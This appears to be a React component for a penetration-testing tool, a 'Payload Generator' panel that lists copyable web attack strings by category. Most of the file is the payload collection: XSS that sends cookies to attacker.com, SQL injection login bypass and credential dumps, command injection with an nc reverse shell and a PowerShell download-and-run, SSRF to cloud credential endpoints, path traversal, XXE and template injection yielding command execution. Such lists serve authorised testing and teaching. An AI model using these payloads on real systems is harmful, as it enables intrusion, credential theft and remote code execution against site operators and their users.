import { useState } from "react";

const PAYLOADS: Record<string, Record<string, string[]>> = {
  XSS: {
    "Basic": [
      `<script>alert('XSS')</script>`,
      `<img src=x onerror=alert('XSS')>`,
      `<svg onload=alert('XSS')>`,
      `"><script>alert(document.cookie)</script>`,
      `javascript:alert('XSS')`,
    ],
    "Cookie Theft": [
      `<script>document.location='http://attacker.com/c?c='+document.cookie</script>`,
      `<img src=x onerror="fetch('http://attacker.com/c?c='+btoa(document.cookie))">`,
      `"><script>new Image().src='http://attacker.com/?c='+document.cookie</script>`,
    ],
    "Bypass Filters": [
      `<ScRiPt>alert('XSS')</sCrIpT>`,
      `<img src="x" onerror="&#97;lert('XSS')">`,
      `<svg><animate onbegin=alert('XSS') attributeName=x dur=1s>`,
      `<details open ontoggle=alert('XSS')>`,
      `<body/onload=alert('XSS')>`,
    ],
    "DOM-Based": [
      `#<script>alert('XSS')</script>`,
      `#javascript:alert('XSS')`,
      `"><img src=1 onerror=alert('XSS')>`,
    ],
  },
  "SQL Injection": {
    "Authentication Bypass": [
      `' OR '1'='1`,
      `' OR 1=1--`,
      `admin'--`,
      `' OR 'x'='x`,
      `') OR ('1'='1`,
      `1' OR '1'='1'/*`,
    ],
    "UNION Based": [
      `' UNION SELECT NULL--`,
      `' UNION SELECT NULL,NULL--`,
      `' UNION SELECT username,password FROM users--`,
      `' UNION SELECT 1,@@version--`,
      `' UNION ALL SELECT NULL,table_name FROM information_schema.tables--`,
    ],
    "Blind Boolean": [
      `' AND 1=1--`,
      `' AND 1=2--`,
      `' AND SUBSTRING(username,1,1)='a'--`,
      `' AND (SELECT COUNT(*) FROM users)>0--`,
    ],
    "Time-Based": [
      `'; WAITFOR DELAY '0:0:5'--`,
      `'; SELECT SLEEP(5)--`,
      `' AND SLEEP(5)--`,
      `' OR 1=1 AND SLEEP(5)--`,
    ],
    "Error-Based": [
      `' AND EXTRACTVALUE(1,CONCAT(0x7e,database()))--`,
      `' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--`,
    ],
  },
  "Command Injection": {
    "Linux": [
      `; ls -la`,
      `| cat /etc/passwd`,
      `&& whoami`,
      "`id`",
      `$(cat /etc/shadow)`,
      `; nc -e /bin/sh attacker.com 4444`,
      `| curl http://attacker.com/$(whoami)`,
    ],
    "Windows": [
      `& dir`,
      `| type C:\\Windows\\win.ini`,
      `&& whoami`,
      `; ipconfig /all`,
      `| net user`,
      `& powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://attacker.com/s.ps1')"`,
    ],
  },
  "SSRF": {
    "Internal Services": [
      `http://127.0.0.1/`,
      `http://localhost/`,
      `http://169.254.169.254/`,
      `http://169.254.169.254/latest/meta-data/`,
      `http://[::1]/`,
      `http://0.0.0.0/`,
    ],
    "Cloud Metadata": [
      `http://169.254.169.254/latest/meta-data/iam/security-credentials/`,
      `http://metadata.google.internal/computeMetadata/v1/`,
      `http://169.254.169.254/metadata/v1/`,
      `http://100.100.100.200/latest/meta-data/`,
    ],
    "Bypass": [
      `http://0x7f000001/`,
      `http://2130706433/`,
      `http://127.1/`,
      `http://①②⑦.①.①.①/`,
      `http://[::ffff:127.0.0.1]/`,
    ],
  },
  "LFI / Path Traversal": {
    "Basic": [
      `../../../etc/passwd`,
      `..%2F..%2F..%2Fetc%2Fpasswd`,
      `....//....//....//etc/passwd`,
      `%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd`,
      `..\\..\\..\\windows\\system32\\drivers\\etc\\hosts`,
    ],
    "PHP Wrappers": [
      `php://filter/convert.base64-encode/resource=index.php`,
      `php://input`,
      `data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=`,
      `expect://id`,
    ],
  },
  "XXE": {
    "Basic": [
      `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>`,
      `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://attacker.com/x">]><root>&xxe;</root>`,
    ],
    "OOB": [
      `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">%xxe;]><root/>`,
    ],
  },
  "SSTI": {
    "Jinja2 (Python)": [
      `{{7*7}}`,
      `{{config}}`,
      `{{''.__class__.__mro__[1].__subclasses__()}}`,
      `{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}`,
    ],
    "Twig (PHP)": [
      `{{7*7}}`,
      `{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}`,
    ],
    "FreeMarker (Java)": [
      String.raw`${7*7}`,
      '<#assign ex="freemarker.template.utility.Execute"?new()>' + "${ex(\"id\")}",
    ],
  },
};

export default function PayloadPanel() {
  const [category, setCategory] = useState(Object.keys(PAYLOADS)[0]);
  const [subcat, setSubcat] = useState(Object.keys(PAYLOADS[Object.keys(PAYLOADS)[0]])[0]);
  const [search, setSearch] = useState("");
  const [copied, setCopied] = useState<number | null>(null);

  const subcats = Object.keys(PAYLOADS[category] || {});
  const payloads = (PAYLOADS[category]?.[subcat] ?? []).filter(p =>
    !search || p.toLowerCase().includes(search.toLowerCase())
  );

  const copy = (p: string, i: number) => {
    navigator.clipboard.writeText(p);
    setCopied(i); setTimeout(() => setCopied(null), 1500);
  };

  const copyAll = () => navigator.clipboard.writeText(payloads.join("\n"));

  return (
    <div className="flex flex-col h-full p-3 bg-slate-950">

      <div className="flex items-center justify-between mb-2 shrink-0">
        <span className="text-xs font-medium text-orange-400 uppercase tracking-wider">Payload Generator</span>
        <span className="text-[10px] text-slate-600 bg-slate-800 border border-slate-700 px-2 py-0.5 rounded">Research / Authorised Testing Only</span>
      </div>

      {/* Category tabs */}
      <div className="flex gap-1 mb-2 flex-wrap shrink-0">
        {Object.keys(PAYLOADS).map(cat => (
          <button key={cat} onClick={() => { setCategory(cat); setSubcat(Object.keys(PAYLOADS[cat])[0]); }}
            className={`text-[10px] px-2 py-1 rounded transition border ${category === cat ? "bg-orange-900/40 border-orange-700 text-orange-300" : "border-slate-700 text-slate-500 hover:text-slate-300"}`}>
            {cat}
          </button>
        ))}
      </div>

      {/* Sub-category */}
      <div className="flex gap-1 mb-2 flex-wrap shrink-0">
        {subcats.map(sc => (
          <button key={sc} onClick={() => setSubcat(sc)}
            className={`text-[10px] px-2 py-0.5 rounded transition ${subcat === sc ? "text-white" : "text-slate-600 hover:text-slate-400"}`}>
            {sc}
          </button>
        ))}
      </div>

      {/* Search + copy all */}
      <div className="flex gap-2 mb-2 shrink-0">
        <input value={search} onChange={e => setSearch(e.target.value)}
          placeholder="Filter payloads..."
          className="flex-1 bg-slate-800 border border-slate-700 rounded px-2 py-1 text-xs outline-none focus:border-orange-500 transition" />
        <button onClick={copyAll}
          className="text-[10px] bg-slate-800 hover:bg-slate-700 border border-slate-700 px-2 rounded transition text-slate-300">
          Copy All
        </button>
      </div>

      {/* Payload list */}
      <div className="flex-1 overflow-y-auto space-y-1">
        {payloads.map((p, i) => (
          <div key={i} className="group bg-slate-900 hover:bg-slate-800 border border-slate-800 hover:border-slate-700 rounded-lg p-2.5 flex items-start gap-2 transition cursor-pointer"
            onClick={() => copy(p, i)}>
            <pre className="flex-1 text-[10px] font-mono text-slate-200 whitespace-pre-wrap break-all leading-relaxed">{p}</pre>
            <span className="text-[10px] text-slate-600 group-hover:text-slate-400 shrink-0 transition">
              {copied === i ? "✓" : "copy"}
            </span>
          </div>
        ))}
        {payloads.length === 0 && (
          <p className="text-slate-500 text-[11px] text-center py-4">No payloads match your filter</p>
        )}
      </div>

    </div>
  );
}
